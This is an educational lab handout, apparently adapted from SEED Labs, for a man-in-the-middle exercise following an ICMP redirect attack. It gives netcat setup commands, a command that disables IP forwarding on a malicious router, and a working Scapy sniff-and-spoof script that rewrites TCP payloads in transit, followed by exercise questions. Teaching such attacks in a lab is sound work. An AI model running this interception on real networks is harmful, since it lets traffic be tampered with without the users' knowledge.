With the ICMP redirect attack, the victim uses your malicious router (`10.9.0.111`) as its router for the destination `192.168.60.5`, so all its packets for that destination go through the malicious router. In this task you change those packets on their way.

> **Note:** The redirect from Task 1 lasts about five minutes; send it again if it has expired.

First, connect a TCP client and server with `netcat`: run the first command in the `host-b1` tab, and the second in the `victim` tab.

```
On the destination, host-b1 (192.168.60.5), start the netcat server:
root@host-b1:~# nc -lp 9090

On the victim, connect to the server:
root@victim:~# nc 192.168.60.5 9090
```

Once the connection is made, type messages on the victim. Each line goes to the destination in one TCP packet, and the destination prints it.

Your task is to replace every occurrence of your first name in the messages with a sequence of A's. The sequence must be as long as your first name. Otherwise you mess up the TCP sequence numbers, and with them the whole TCP connection.

### Disabling IP forwarding

The malicious router has IP forwarding on, so it works as a router and forwards packets for others. For the MITM attack it must stop forwarding: instead, it intercepts each packet, makes a change, and sends out a new packet. To do that, turn IP forwarding off, in the `mal-router` tab:

```
root@mal-router:~# sysctl net.ipv4.ip_forward=0
```

### MITM code

With IP forwarding off, your program takes over forwarding the packets from the victim to the destination, after it changes them. A packet's destination is not the malicious router, so the kernel does not give the packet to a program; it simply drops it. A sniffer program, though, still gets the packet from the kernel. So you build this MITM attack with the sniff-and-spoof technique.

SEED's sample sniff-and-spoof program, `/home/seed/lab/mitm_sample.py`, captures TCP packets and makes some changes before it sends them out. Run it on `mal-router`, where the interface `eth0` is the one on the LAN.

```python
#!/usr/bin/env python3
from scapy.all import *

def spoof_pkt(pkt):
   newpkt = IP(bytes(pkt[IP]))
   del(newpkt.chksum)
   del(newpkt[TCP].payload)
   del(newpkt[TCP].chksum)

   if pkt[TCP].payload:
       data = pkt[TCP].payload.load
       print("*** %s, length: %d" % (data, len(data)))

       # Replace a pattern
       newdata = data.replace(b'seedlabs', b'AAAAAAAA')

       send(newpkt/newdata)
   else:
       send(newpkt)

f = 'tcp'
pkt = sniff(iface='eth0', filter=f, prn=spoof_pkt)
```

The code above captures all the TCP packets, including the ones the program sends itself, which slows it down. Change the filter so that it does not capture its own packets.

> **Differs from SEED:** The prompts show this lab's hosts.

> **Questions:** Once your attack works:
>
> - Question 4: Your MITM program needs to capture the traffic in one direction only. Which direction, and why?
>
> - Question 5: To capture the `nc` traffic from A (`10.9.0.5`), your filter can use A's IP address or its MAC address. Both may work, but one of them is not a good choice and creates issues. Try both: which is the right choice, and why?
